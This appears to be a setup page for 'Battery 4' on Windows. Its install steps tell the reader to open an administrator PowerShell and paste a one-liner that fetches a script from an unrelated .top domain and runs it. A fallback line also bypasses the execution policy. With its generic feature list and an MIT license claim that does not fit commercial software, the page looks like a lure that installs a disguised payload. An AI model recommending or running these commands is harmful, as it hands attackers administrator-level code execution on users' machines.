# Battery 4 Windows Setup Notes

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Battery 4 features on Windows desktop
- Install and configure Battery 4 for daily use
- Import, edit, and export with Battery 4 tools
- Tune settings and profiles inside Battery 4
- Integrate Battery 4 into your existing workflow

## License

MIT. See `LICENSE.txt`.
